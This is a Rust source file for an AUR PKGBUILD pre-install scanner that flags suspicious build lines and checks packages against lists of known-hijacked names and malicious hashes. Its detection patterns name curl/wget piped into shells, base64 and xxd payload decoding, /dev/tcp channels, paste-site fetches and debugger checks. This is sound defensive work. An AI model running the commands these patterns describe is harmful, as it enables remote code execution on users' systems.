//! AUR PKGBUILD safety scanner (pre-install tripwire; hit  ask before continue).
//!
//! Heuristics + 2026 campaigns: Atomic Arch (npm/bun infostealer),
//! openconnect-sso (`sudo` + validator, Tor stage2), early-August
//! (ELF as generic build tool). See sudo_escalation_line, onion_address_line,
//! decoy_tool_binary_line, KNOWN_COMPROMISED_AUR_PACKAGES, KNOWN_MALICIOUS_SHA256.

use crate::theme::Themed;
use colored::Colorize;
use std::io::{self, Write};

use crate::*;

/// Raw file from AUR cgit. None = nothing to check (not "clean").
pub(crate) fn fetch_aur_file(pkg: &str, filename: &str) -> Option<String> {
    let url = format!(
        "https://aur.archlinux.org/cgit/aur.git/plain/{}?h={}",
        filename, pkg
    );
    let text = crate::http::get(&url, 10)?;
    if text.trim().is_empty() {
        None
    } else {
        Some(text)
    }
}

pub(crate) fn fetch_aur_pkgbuild(pkg: &str) -> Option<String> {
    fetch_aur_file(pkg, "PKGBUILD")
}

/// `install=` hook name (runs as root; Atomic Arch 2026 used this).
/// Bash sourcing keeps the LAST assignment, so the scan must too:
/// `install=legit.install` followed by `install=evil.install` used to
/// make the scanner audit the file that never runs.
pub(crate) fn parse_install_filename(pkgbuild_text: &str) -> Option<String> {
    let mut last: Option<String> = None;
    for line in pkgbuild_text.lines() {
        let l = line.trim();
        if l.starts_with('#') {
            continue;
        }
        if let Some(rest) = l.strip_prefix("install=") {
            let value = strip_trailing_comment(rest);
            let name = value.trim().trim_matches('\'').trim_matches('"');
            // An empty value is still an assignment: it empties the
            // variable, meaning no hook runs at all.
            last = Some(name.to_string());
        }
    }
    last.filter(|n| !n.is_empty())
}

/// Like parse_install_filename, also expands $pkgname/$pkgbase. None if unresolved.
pub(crate) fn resolve_install_filename(pkgbuild_text: &str) -> Option<String> {
    let raw = parse_install_filename(pkgbuild_text)?;
    if !raw.contains('$') {
        return Some(raw);
    }
    let pkgname = simple_var(pkgbuild_text, "pkgname");
    let pkgbase = simple_var(pkgbuild_text, "pkgbase");
    let resolved = raw
        .replace("${pkgname}", pkgname.as_deref().unwrap_or("\u{0}"))
        .replace("$pkgname", pkgname.as_deref().unwrap_or("\u{0}"))
        .replace("${pkgbase}", pkgbase.as_deref().unwrap_or("\u{0}"))
        .replace("$pkgbase", pkgbase.as_deref().unwrap_or("\u{0}"));
    if resolved.contains('$') || resolved.contains('\u{0}') {
        None
    } else {
        Some(resolved)
    }
}

/// Strip trailing `# comment` (bash word-boundary rule; keep `#` inside quotes).
/// Prevents install=... # note from breaking .install discovery.
fn strip_trailing_comment(rest: &str) -> &str {
    let trimmed = rest.trim_start();
    let lead_ws = rest.len() - trimmed.len();
    let bytes = trimmed.as_bytes();
    if let Some(&first) = bytes.first()
        && (first == b'\'' || first == b'"')
    {
        if let Some(close_rel) = trimmed[1..].find(first as char) {
            return &rest[..lead_ws + close_rel + 2];
        }
        return rest; // unterminated quote - nothing sane to cut, leave as-is
    }
    let mut prev_was_space = true; // start of the (already-trimmed) value counts as a boundary
    for (i, c) in trimmed.char_indices() {
        if c == '#' && prev_was_space {
            return &rest[..lead_ws + i];
        }
        prev_was_space = c.is_whitespace();
    }
    rest
}

/// First scalar key=value (None for arrays like pkgname=(a b)).
/// Last assignment wins, like bash sourcing: an earlier scalar is
/// shadowed by a later one, and a trailing array assignment means the
/// variable is no longer a scalar at all.
fn simple_var(source: &str, key: &str) -> Option<String> {
    let needle = format!("{}=", key);
    let mut last: Option<String> = None;
    for line in source.lines() {
        let l = line.trim();
        if l.starts_with('#') {
            continue;
        }
        if let Some(rest) = l.strip_prefix(&needle) {
            if rest.trim_start().starts_with('(') {
                // Array assignment: not a scalar. It shadows anything
                // before it, but expansion over it stays None.
                last = None;
                continue;
            }
            let value = strip_trailing_comment(rest);
            let v = value.trim().trim_matches('\'').trim_matches('"');
            last = Some(v.to_string());
        }
    }
    last.filter(|v| !v.is_empty())
}

/// curl/wget eventually piped into sh/bash/zsh/source (loose on flags/whitespace).
pub(crate) fn curl_pipe_shell_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    // A comment could carry its own '|' (or even the words "| sh").
    let lower = strip_shell_comment(l).to_lowercase();
    let has_fetcher = lower.contains("curl ")
        || lower.contains("curl\t")
        || lower.contains("wget ")
        || lower.contains("wget\t");
    if !has_fetcher || !lower.contains('|') {
        return false;
    }
    let after_pipe = lower.split_once('|').map(|x| x.1).unwrap_or("").trim();
    let mut tokens = after_pipe.split_whitespace();
    let mut first = tokens.next().unwrap_or("");
    // `env sh` / `env -S bash` wrapper - skip past `env` and its flags to
    // the actual interpreter token.
    if first == "env" {
        first = tokens.find(|t: &&str| !t.starts_with('-')).unwrap_or("");
    }
    // Basename so /bin/sh and ./sh match bare shell names.
    let basename = first.rsplit('/').next().unwrap_or(first);
    ["sh", "bash", "zsh", "source", "."].contains(&basename)
}

#[cfg(test)]
pub(crate) fn is_curl_pipe_shell(source: &str) -> bool {
    source.lines().any(curl_pipe_shell_line)
}

/// First matching line number (1-indexed), if any.
pub(crate) fn line_of_curl_pipe_shell(source: &str) -> Option<usize> {
    source.lines().position(curl_pipe_shell_line).map(|i| i + 1)
}

/// base64 -d/--decode (rare in legit PKGBUILDs; often obfuscation).
pub(crate) fn base64_decode_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    lower.contains("base64 -d") || lower.contains("base64 --decode") || lower.contains("base64 -D")
}

#[cfg(test)]
pub(crate) fn is_base64_decode(source: &str) -> bool {
    source.lines().any(base64_decode_line)
}

pub(crate) fn line_of_base64_decode(source: &str) -> Option<usize> {
    source.lines().position(base64_decode_line).map(|i| i + 1)
}

/// Cut an unquoted trailing `# comment` from a command line (bash rule:
/// `#` starts a comment at a word boundary, never inside quotes and
/// never mid-word). The pipe-receiver checks look at the text after the
/// LAST `|`, so a comment containing a pipe used to hide the real
/// receiver: `gunzip -c p.gz | sh  # data | shell` read as a pipe into
/// "shell" and stayed silent. Returns the command part only.
fn strip_shell_comment(line: &str) -> &str {
    let mut quote: Option<char> = None;
    let mut escaped = false;
    let mut prev_space = true;
    for (i, c) in line.char_indices() {
        if escaped {
            escaped = false;
            prev_space = false;
            continue;
        }
        match quote {
            Some(q) => {
                if c == '\\' {
                    escaped = true;
                } else if c == q {
                    quote = None;
                }
            }
            None => {
                if c == '\\' {
                    escaped = true;
                } else if c == '\'' || c == '"' {
                    quote = Some(c);
                } else if c == '#' && prev_space {
                    return &line[..i];
                }
            }
        }
        prev_space = c.is_whitespace();
    }
    line
}

/// Last `|` stage is a shell? (decoders often sit mid-pipeline).
fn pipes_into_shell(lower_line: &str) -> bool {
    // Trailing comments may themselves contain '|': cut them first.
    let command = strip_shell_comment(lower_line);
    let after_pipe = command.rsplit('|').next().unwrap_or("").trim();
    let mut tokens = after_pipe.split_whitespace();
    let mut first = tokens.next().unwrap_or("");
    if first == "env" {
        first = tokens.find(|t: &&str| !t.starts_with('-')).unwrap_or("");
    }
    let basename = first.rsplit('/').next().unwrap_or(first);
    ["sh", "bash", "zsh", "source", "."].contains(&basename)
}

/// base64 -d | sh (decoded payload runs immediately).
pub(crate) fn base64_pipe_shell_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let has_decode = lower.contains("base64 -d") || lower.contains("base64 --decode");
    if !has_decode || !lower.contains('|') {
        return false;
    }
    pipes_into_shell(&lower)
}

#[cfg(test)]
pub(crate) fn is_base64_pipe_shell(source: &str) -> bool {
    source.lines().any(base64_pipe_shell_line)
}

pub(crate) fn line_of_base64_pipe_shell(source: &str) -> Option<usize> {
    source
        .lines()
        .position(base64_pipe_shell_line)
        .map(|i| i + 1)
}

/// xxd -r -p | shell (hex-encoded payload; flag order flexible).
pub(crate) fn xxd_pipe_shell_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    if !lower.contains("xxd") || !lower.contains('|') {
        return false;
    }
    let has_reverse = lower.contains(" -r") || lower.contains("-rp") || lower.contains("-pr");
    let has_plain = lower.contains(" -p") || lower.contains("-rp") || lower.contains("-pr");
    if !(has_reverse && has_plain) {
        return false;
    }
    pipes_into_shell(&lower)
}

#[cfg(test)]
pub(crate) fn is_xxd_pipe_shell(source: &str) -> bool {
    source.lines().any(xxd_pipe_shell_line)
}

pub(crate) fn line_of_xxd_pipe_shell(source: &str) -> Option<usize> {
    source.lines().position(xxd_pipe_shell_line).map(|i| i + 1)
}

/// source/`.` of <(curl/wget ...) - process-subst remote exec.
pub(crate) fn source_process_subst_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    if !lower.contains("<(") || !(lower.contains("curl") || lower.contains("wget")) {
        return false;
    }
    lower.contains("source ") || lower.starts_with(". <(") || lower.starts_with(".<(")
}

#[cfg(test)]
pub(crate) fn is_source_process_subst(source: &str) -> bool {
    source.lines().any(source_process_subst_line)
}

pub(crate) fn line_of_source_process_subst(source: &str) -> Option<usize> {
    source
        .lines()
        .position(source_process_subst_line)
        .map(|i| i + 1)
}

/// sh/bash/zsh/python/perl/node/... fed a curl/wget process substitution
/// (`bash <(curl -sL url)`) -- runs fetched remote content with no pipe
/// and no command substitution for the other checks to key on.
/// `source <(...)` is the separate source_process_subst check; data-tool
/// consumers (`diff <(curl a) <(curl b)`, `jq <(...)` ...) don't execute
/// and stay clean.
pub(crate) fn interp_process_subst_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    if !lower.contains("<(") || !(lower.contains("curl ") || lower.contains("wget ")) {
        return false;
    }
    let head = lower.split("<(").next().unwrap_or("").trim();
    let mut tokens = head.split_whitespace();
    let mut first = tokens.next().unwrap_or("");
    // `env`/`sudo`/`nohup` wrappers: skip to the actual interpreter.
    if matches!(first, "env" | "sudo" | "nohup") {
        first = tokens.find(|t: &&str| !t.starts_with('-')).unwrap_or("");
    }
    let basename = first.rsplit('/').next().unwrap_or(first);
    matches!(
        basename,
        "sh" | "bash"
            | "zsh"
            | "ksh"
            | "dash"
            | "source"
            | "."
            | "perl"
            | "ruby"
            | "irb"
            | "node"
            | "nodejs"
            | "deno"
            | "php"
            | "Rscript"
    ) || basename.starts_with("python")
        || basename.starts_with("pypy")
        || basename.starts_with("lua")
}

pub(crate) fn line_of_interp_process_subst(source: &str) -> Option<usize> {
    source
        .lines()
        .position(interp_process_subst_line)
        .map(|i| i + 1)
}

/// Last `|` stage is a scripting interpreter. Superset of
/// [`pipes_into_shell`]: decoders/decompressors and fetchers piped into
/// python/perl/node/... execute just as much as into sh. Read-only data
/// tools (awk/sed/grep/jq/head/...) are deliberately absent: `curl | jq`
/// reads, it doesn't run.
fn pipes_into_interpreter(lower_line: &str) -> bool {
    // Same trailing-comment hazard as pipes_into_shell.
    let command = strip_shell_comment(lower_line);
    let after_pipe = command.rsplit('|').next().unwrap_or("").trim();
    let mut tokens = after_pipe.split_whitespace();
    let mut first = tokens.next().unwrap_or("");
    if matches!(first, "env" | "sudo") {
        first = tokens.find(|t: &&str| !t.starts_with('-')).unwrap_or("");
    }
    let basename = first.rsplit('/').next().unwrap_or(first);
    matches!(
        basename,
        "sh" | "bash"
            | "zsh"
            | "ksh"
            | "dash"
            | "source"
            | "."
            | "perl"
            | "ruby"
            | "irb"
            | "node"
            | "nodejs"
            | "deno"
            | "bun"
            | "php"
            | "Rscript"
    ) || basename.starts_with("python")
        || basename.starts_with("pypy")
        || basename.starts_with("lua")
}

/// curl/wget piped into a scripting interpreter (`curl ... | python3 -`)
/// -- remote code execution with no shell anywhere in the pipeline.
/// Shell receivers (`curl | sh`) are curl_pipe_shell's finding, so this
/// check only fires when the last stage is a non-shell interpreter --
/// otherwise one pipeline would produce two findings.
pub(crate) fn fetch_piped_to_interpreter_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    // Comments may contain '|' or the word "curl" -- not commands.
    let lower = strip_shell_comment(l).to_lowercase();
    let has_fetcher = lower.contains("curl ")
        || lower.contains("curl\t")
        || lower.contains("wget ")
        || lower.contains("wget\t");
    if !has_fetcher || !lower.contains('|') {
        return false;
    }
    pipes_into_interpreter(&lower) && !pipes_into_shell(&lower)
}

pub(crate) fn line_of_fetch_piped_to_interpreter(source: &str) -> Option<usize> {
    source
        .lines()
        .position(fetch_piped_to_interpreter_line)
        .map(|i| i + 1)
}

/// Decompressor piped straight into a shell/interpreter (`gunzip -c p.gz
/// | sh`, `zstd -dc p.zst | bash`, `unzip -p p.zip | sh`, `tar -xO | sh`,
/// ...) -- the inline-payload sibling of curl|sh: the executable content
/// is stashed compressed instead of fetched.
pub(crate) fn decompress_pipe_shell_line(line: &str) -> bool {
    const DECOMPRESSORS: &[&str] = &[
        "zcat",
        "gzcat",
        "gunzip",
        "gzip -d",
        "zstd -d",
        "unzstd",
        "xz -d",
        "unxz",
        "lzma -d",
        "unlzma",
        "bzip2 -d",
        "bunzip2",
        "lz4 -d",
        "brotli -d",
        "7z x",
        "7za x",
        "7z e",
        "7za e",
        "unzip -p",
        "unzip -o -p",
        "openssl enc -d",
        "openssl zlib -d",
    ];
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    if !lower.contains('|') {
        return false;
    }
    let decompressor = DECOMPRESSORS.iter().any(|d| lower.contains(d))
        || l.split('|').any(tar_stage_writes_to_stdout);
    decompressor && pipes_into_interpreter(&lower)
}

/// `tar`/`bsdtar`/`gtar` writing extracted file bodies to stdout (`-xO`
/// fused into one cluster like `-xOzf`, split `-x -O`, or the long
/// `--to-stdout`; the long form counts on its own, like the old literal
/// did). Runs on the original line with per-char flag scanning because
/// tar flags are case-sensitive: in extract mode lowercase `-o` means
/// --no-same-owner, not stdout, and a pre-lowercased substring could
/// never see the `-O` at all (the old "tar -xO" entry was dead against
/// the lowercased line and hid the whole tar branch).
fn tar_stage_writes_to_stdout(stage: &str) -> bool {
    let mut tokens = stage.split_whitespace();
    let mut prog = tokens.next().unwrap_or("");
    if matches!(prog, "sudo" | "env" | "nohup") {
        prog = tokens.find(|t: &&str| !t.starts_with('-')).unwrap_or("");
    }
    if !matches!(
        prog.rsplit('/').next().unwrap_or(prog),
        "tar" | "bsdtar" | "gtar"
    ) {
        return false;
    }
    let mut extract = false;
    let mut short_stdout = false;
    let mut long_stdout = false;
    for tok in tokens {
        if let Some(long) = tok.strip_prefix("--") {
            match long.split('=').next().unwrap_or(long) {
                "to-stdout" => long_stdout = true,
                "extract" | "get" => extract = true,
                _ => {}
            }
        } else if tok.starts_with('-') && tok.len() > 1 {
            for c in tok.chars().skip(1) {
                match c {
                    'x' => extract = true,
                    'O' => short_stdout = true,
                    _ => {}
                }
            }
        }
    }
    (extract && short_stdout) || long_stdout
}

pub(crate) fn line_of_decompress_pipe_shell(source: &str) -> Option<usize> {
    source
        .lines()
        .position(decompress_pipe_shell_line)
        .map(|i| i + 1)
}

/// /dev/tcp or /dev/udp redirection (`exec 3<>/dev/tcp/host/port`) --
/// opens a raw network channel from inside bash. Nothing in a legit
/// build needs it; the sh -c variant is separately caught by shell_c.
pub(crate) fn dev_tcp_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    lower.contains("/dev/tcp/") || lower.contains("/dev/udp/")
}

pub(crate) fn line_of_dev_tcp(source: &str) -> Option<usize> {
    source.lines().position(dev_tcp_line).map(|i| i + 1)
}

/// Delimiter word of a `<<`/`<<-` heredoc starting on this line, plus
/// whether the command before `<<` is itself a shell interpreter.
/// `<<<` (here-string) does not count.
fn shell_heredoc_start(line: &str) -> Option<(bool, &str)> {
    let op = line.find("<<")?;
    if line[op + 2..].starts_with('<') {
        return None; // here-string
    }
    let mut rest = &line[op + 2..];
    rest = rest.strip_prefix('-').unwrap_or(rest);
    let rest = rest.trim_start();
    let (raw, _after) = if let Some(r) = rest.strip_prefix('\'') {
        let end = r.find('\'')?;
        (&r[..end], &r[end + 1..])
    } else if let Some(r) = rest.strip_prefix('"') {
        let end = r.find('"')?;
        (&r[..end], &r[end + 1..])
    } else {
        // `bash <<EOF` (end of line) is as legal as `cat <<EOF > f` --
        // no terminator means the delimiter runs to the end.
        let end = rest
            .find(|c: char| c.is_whitespace() || c == ';' || c == '|')
            .unwrap_or(rest.len());
        (&rest[..end], &rest[end..])
    };
    if raw.is_empty()
        || !raw
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-' || c == '.')
    {
        return None;
    }
    let head = line[..op].trim().to_lowercase();
    let mut tokens = head.split_whitespace();
    let mut first = tokens.next().unwrap_or("");
    if matches!(first, "env" | "sudo" | "nohup") {
        first = tokens.find(|t: &&str| !t.starts_with('-')).unwrap_or("");
    }
    let basename = first.rsplit('/').next().unwrap_or(first);
    let head_is_shell = matches!(basename, "sh" | "bash" | "zsh" | "ksh" | "dash")
        // `cat <<EOF | sh` -- the heredoc is piped into a shell even
        // though the command before `<<` isn't one.
        || (line.to_lowercase().contains('|') && pipes_into_shell(&line.to_lowercase()));
    Some((head_is_shell, raw))
}

/// A heredoc fed to a shell interpreter (`bash <<EOF ... EOF`) or piped
/// into one (`cat <<EOF | sh`), or a heredoc body that fetches/decodes
/// remote content -- the fetch and the execution live on different
/// lines, so single-line checks never see them together. Legit
/// `cat <<EOF > file` document writes stay clean.
pub(crate) fn line_of_shell_heredoc_exec(source: &str) -> Option<usize> {
    let lines: Vec<&str> = source.lines().collect();
    let mut i = 0;
    while i < lines.len() {
        let l = lines[i].trim();
        let heredoc = if l.starts_with('#') {
            None
        } else {
            shell_heredoc_start(l)
        };
        if let Some((head_is_shell, delim)) = heredoc {
            let mut body_hits = false;
            let mut body_nonempty = false;
            let mut j = i + 1;
            while j < lines.len() {
                let body = lines[j].trim();
                if body == delim {
                    break;
                }
                if !body.is_empty() && !body.starts_with('#') {
                    body_nonempty = true;
                }
                let bl = body.to_lowercase();
                if bl.contains("curl ")
                    || bl.contains("curl\t")
                    || bl.contains("wget ")
                    || bl.contains("wget\t")
                    || bl.contains("base64 -d")
                    || bl.contains("base64 --decode")
                    || bl.contains("xxd -r")
                    || bl.contains("/dev/tcp/")
                    || bl.contains("/dev/udp/")
                {
                    body_hits = true;
                }
                j += 1;
            }
            if body_hits || (head_is_shell && body_nonempty) {
                return Some(i + 1);
            }
            i = j; // skip past the (clean) heredoc body
        }
        i += 1;
    }
    None
}

/// chmod 777 / a+rwx (overly permissive for a build script).
pub(crate) fn chmod_777_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    lower.contains("chmod") && (lower.contains("777") || lower.contains("a+rwx"))
}

#[cfg(test)]
pub(crate) fn is_chmod_777(source: &str) -> bool {
    source.lines().any(chmod_777_line)
}

pub(crate) fn line_of_chmod_777(source: &str) -> Option<usize> {
    source.lines().position(chmod_777_line).map(|i| i + 1)
}

/// Bare IPv4 literal (legit builds use domains). FP: version "1.2.3.4" - review only.
pub(crate) fn line_has_raw_ipv4(source: &str) -> bool {
    let bytes = source.as_bytes();
    let is_boundary = |c: Option<u8>| !matches!(c, Some(b) if b.is_ascii_digit() || b == b'.');

    let chars: Vec<char> = source.chars().collect();
    let n = chars.len();
    let mut i = 0;
    while i < n {
        if chars[i].is_ascii_digit() {
            let start = i;
            let mut j = i;
            let mut octets = 0;
            let mut ok = true;
            loop {
                let mut k = j;
                while k < n && chars[k].is_ascii_digit() && k - j < 3 {
                    k += 1;
                }
                if k == j {
                    ok = false;
                    break;
                }
                let octet: u32 = chars[j..k]
                    .iter()
                    .collect::<String>()
                    .parse()
                    .unwrap_or(999);
                if octet > 255 {
                    ok = false;
                    break;
                }
                octets += 1;
                j = k;
                if octets == 4 {
                    break;
                }
                if j < n && chars[j] == '.' {
                    j += 1;
                } else {
                    ok = false;
                    break;
                }
            }
            if ok && octets == 4 {
                let before_ok = is_boundary(
                    bytes
                        .get(start.wrapping_sub(1))
                        .copied()
                        .filter(|_| start > 0),
                );
                let after_ok = is_boundary(chars.get(j).map(|c| *c as u8));
                let before_ok = start == 0 || before_ok;
                if before_ok && after_ok {
                    return true;
                }
            }
            i = start + 1;
        } else {
            i += 1;
        }
    }
    false
}

#[cfg(test)]
pub(crate) fn contains_raw_ipv4(source: &str) -> bool {
    source.lines().any(line_has_raw_ipv4)
}

pub(crate) fn line_of_raw_ipv4(source: &str) -> Option<usize> {
    source.lines().position(line_has_raw_ipv4).map(|i| i + 1)
}

/// Long run of \xHH escapes (shellcode-ish); not bare hex (checksums are fine).
pub(crate) fn hex_escape_payload_line(line: &str) -> bool {
    const THRESHOLD: usize = 8; // consecutive \xHH escapes in one line
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let bytes = l.as_bytes();
    let mut i = 0;
    let mut run = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'\\'
            && i + 3 < bytes.len()
            && (bytes[i + 1] == b'x' || bytes[i + 1] == b'X')
            && bytes[i + 2].is_ascii_hexdigit()
            && bytes[i + 3].is_ascii_hexdigit()
        {
            run += 1;
            if run >= THRESHOLD {
                return true;
            }
            i += 4;
        } else {
            run = 0;
            i += 1;
        }
    }
    false
}

#[cfg(test)]
pub(crate) fn is_hex_escape_payload(source: &str) -> bool {
    source.lines().any(hex_escape_payload_line)
}

pub(crate) fn line_of_hex_escape_payload(source: &str) -> Option<usize> {
    source
        .lines()
        .position(hex_escape_payload_line)
        .map(|i| i + 1)
}

/// Fetch from paste sites (2018 acroread/balz/minergate staging).
pub(crate) fn paste_site_fetch_line(line: &str) -> bool {
    const HOSTS: &[&str] = &[
        "pastebin.com/raw",
        "hastebin.com/raw",
        "hastebin.com/share",
        "dpaste.com",
        "dpaste.org",
        "ix.io",
        "0x0.st",
        "transfer.sh",
        "paste.ee",
        "termbin.com",
    ];
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    if !(lower.contains("curl") || lower.contains("wget")) {
        return false;
    }
    HOSTS.iter().any(|h| lower.contains(h))
}

#[cfg(test)]
pub(crate) fn is_paste_site_fetch(source: &str) -> bool {
    source.lines().any(paste_site_fetch_line)
}

pub(crate) fn line_of_paste_site_fetch(source: &str) -> Option<usize> {
    source
        .lines()
        .position(paste_site_fetch_line)
        .map(|i| i + 1)
}

/// `compromised.txt` marker (2018 acroread takeover IOC).
pub(crate) fn compromised_marker_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    l.contains("compromised.txt")
}

#[cfg(test)]
pub(crate) fn has_compromised_marker(source: &str) -> bool {
    source.lines().any(compromised_marker_line)
}

pub(crate) fn line_of_compromised_marker(source: &str) -> Option<usize> {
    source
        .lines()
        .position(compromised_marker_line)
        .map(|i| i + 1)
}

/// Exact package-name IOCs (rotates; high confidence). Atomic Arch 2026
/// npm/bun names; openconnect-sso mechanism  sudo_escalation_line.
const KNOWN_MALICIOUS_PACKAGE_NAMES: &[&str] = &["atomic-lockfile", "js-digest", "lockfile-js"];

/// openconnect-sso stage hashes; exact sha256sums=() match = known-bad.
const KNOWN_MALICIOUS_SHA256: &[&str] = &[
    "e73a35b3e75e94746428d1a207703d6335933deadee7d1d9c9d0328df7b9df77",
    "2d25d2ea313767fae5808164224cf6ad610ab09546d1e5a6f033eedbfd98a281",
    "06c857c8ca798d50c765b4de39e6c4f272ecb57bc8316a8ed4c0fdf02fb59502",
];

#[cfg(test)]
pub(crate) fn contains_known_malicious_hash(source: &str) -> Option<&'static str> {
    KNOWN_MALICIOUS_SHA256
        .iter()
        .copied()
        .find(|h| source.contains(h))
}

/// First matching line + hash, if any.
pub(crate) fn line_of_known_malicious_hash(source: &str) -> Option<(usize, &'static str)> {
    for (i, line) in source.lines().enumerate() {
        if let Some(h) = KNOWN_MALICIOUS_SHA256
            .iter()
            .copied()
            .find(|h| line.contains(h))
        {
            return Some((i + 1, h));
        }
    }
    None
}

#[cfg(test)]
pub(crate) fn contains_known_malicious_package(source: &str) -> Option<&'static str> {
    KNOWN_MALICIOUS_PACKAGE_NAMES
        .iter()
        .copied()
        .find(|name| source.contains(name))
}

/// First matching line + package name, if any.
pub(crate) fn line_of_known_malicious_package(source: &str) -> Option<(usize, &'static str)> {
    for (i, line) in source.lines().enumerate() {
        if let Some(name) = KNOWN_MALICIOUS_PACKAGE_NAMES
            .iter()
            .copied()
            .find(|n| line.contains(n))
        {
            return Some((i + 1, name));
        }
    }
    None
}

/// Known-hijacked AUR pkgbases (early-Aug 2026 + openconnect-sso,
/// storageexplorer-bin). Target package name, not mid-build deps.
/// Absence ≠ clean - decoy_tool_binary_line is the generic backstop.
const KNOWN_COMPROMISED_AUR_PACKAGES: &[&str] = &[
    "openconnect-sso",
    "archutil",
    "bigwebapp-manager",
    "boringssl-git",
    "cinnamon-no-nemo",
    "duhh",
    "eden-nightly",
    "garlic-decompiler-gui",
    "gigolo-git",
    "gitarbor-bin",
    "icloudpd",
    "imago-bin",
    "juicebox-plus-git",
    "magic-context-dashboard-bin",
    "option-term",
    "pagerduty-short-circuiter",
    "portless",
    "pylnker-git",
    "python-libipld-git",
    "python-numkong",
    "python-parallax",
    "python-ultraplot-git",
    "ramses-git",
    "src-cli-bin",
    "steamidra-bin",
    "stirling-pdf-desktop-bin",
    "wiki-go",
    "windscribe-cli-v2-bin",
    "storageexplorer-bin",
];

/// Exact case-insensitive match vs KNOWN_COMPROMISED_AUR_PACKAGES (not substring).
pub(crate) fn is_known_compromised_package(pkg: &str) -> bool {
    KNOWN_COMPROMISED_AUR_PACKAGES
        .iter()
        .any(|p| p.eq_ignore_ascii_case(pkg))
}

/// Finding if `name` is on KNOWN_COMPROMISED_AUR_PACKAGES (install + --scan).
fn known_compromised_package_finding(name: &str) -> Option<(String, Finding)> {
    is_known_compromised_package(name).then(|| {
        (
            "pkgbase".to_string(),
            Finding {
                line: 0,
                severity: Severity::ConfirmedIoc,
                message: format!(
                    "'{}' is itself on the publicly confirmed list of AUR packages hijacked in the early-August 2026 wave - installing it pulls whatever the current maintainer has pushed, confirmed-malicious history or not",
                    name
                ),
            },
        )
    })
}

/// Decoy build-tool names (early-Aug 2026 ELF disguise). Separate from package blocklist.
const DECOY_TOOL_BINARY_NAMES: &[&str] = &[
    "linter",
    "hasher",
    "minifier",
    "validator",
    "converter",
    "indexer",
    "encryptor",
    "checker",
    "tagger",
    "parser",
    "preprocessor",
    "generator",
    "assembler",
    "packer",
    "compressor",
    "serializer",
    "migrator",
    "optimizer",
    "merger",
];

/// install -Dm755/chmod +x of a DECOY_TOOL_BINARY_NAMES under bin/.
/// Suspicious only (legit tools share those names); early-Aug 2026 disguise.
pub(crate) fn decoy_tool_binary_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let installs_executable = lower.contains("install")
        && (lower.contains("-dm755")
            || lower.contains("-dm 755")
            || lower.contains("-m755")
            || lower.contains("-m 755"))
        || lower.contains("chmod +x")
        || lower.contains("chmod 755");
    if !installs_executable {
        return false;
    }
    DECOY_TOOL_BINARY_NAMES.iter().any(|name| {
        // Match the name as its own path segment/word, not as a substring
        // of something longer (e.g. "validators.conf" shouldn't hit).
        lower
            .split(|c: char| c == '/' || c.is_whitespace() || c == '"' || c == '\'')
            .any(|tok| tok == *name)
    })
}

#[cfg(test)]
pub(crate) fn has_decoy_tool_binary(source: &str) -> bool {
    source.lines().any(decoy_tool_binary_line)
}

pub(crate) fn line_of_decoy_tool_binary(source: &str) -> Option<usize> {
    source
        .lines()
        .position(decoy_tool_binary_line)
        .map(|i| i + 1)
}

/// Anti-sandbox / anti-debugger fingerprinting: checking `TracerPid` in
/// `/proc/self/status`, or probing whether `LD_PRELOAD`/`LD_LIBRARY_PATH`
/// are set, is how malware checks whether it's being watched (a
/// debugger, strace, or a sandbox like ours) before deciding whether to
/// misbehave. Not tied to a specific disclosed campaign, so Suspicious.
///
/// FP note: legitimate builds sometimes *export* these vars for their
/// own linking needs (`export` lines are excluded). `/proc/self/status`
/// and `TracerPid` have no legitimate PKGBUILD use, so a bare reference
/// is enough on its own.
pub(crate) fn sandbox_evasion_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();

    if lower.contains("tracerpid") || lower.contains("/proc/self/status") {
        return true;
    }

    // Only flag LD_PRELOAD/LD_LIBRARY_PATH when the line *reads back*
    // the variable to branch on it, not when it merely sets one.
    let mentions_ld_var = lower.contains("ld_preload") || lower.contains("ld_library_path");
    if !mentions_ld_var || lower.trim_start().starts_with("export ") {
        return false;
    }
    lower.contains("-n \"$")
        || lower.contains("-z \"$")
        || lower.contains("printenv")
        || lower.contains("grep")
        || lower.contains("env |")
        || lower.contains("env|")
}

#[cfg(test)]
pub(crate) fn has_sandbox_evasion(source: &str) -> bool {
    source.lines().any(sandbox_evasion_line)
}

pub(crate) fn line_of_sandbox_evasion(source: &str) -> Option<usize> {
    source.lines().position(sandbox_evasion_line).map(|i| i + 1)
}

/// npm/bun/yarn flags confirmed to take a value (so e.g. `--cache
/// "$srcdir/npm-cache"` isn't mistaken for installing a package named
/// after the cache path). Only add a flag here once verified -- an
/// unverified *boolean* flag added by mistake would let a malicious
/// PKGBUILD hide a real package behind it (`npm install --foo evil-pkg`
/// skips `evil-pkg` as `--foo`'s "value" while real npm still installs
/// it). Missing a real value-taking flag just means an extra prompt.
const NPM_VALUE_TAKING_FLAGS: &[&str] = &["--cache", "--registry", "--prefix", "--tag"];

/// Same idea, pip's own documented value-taking flags.
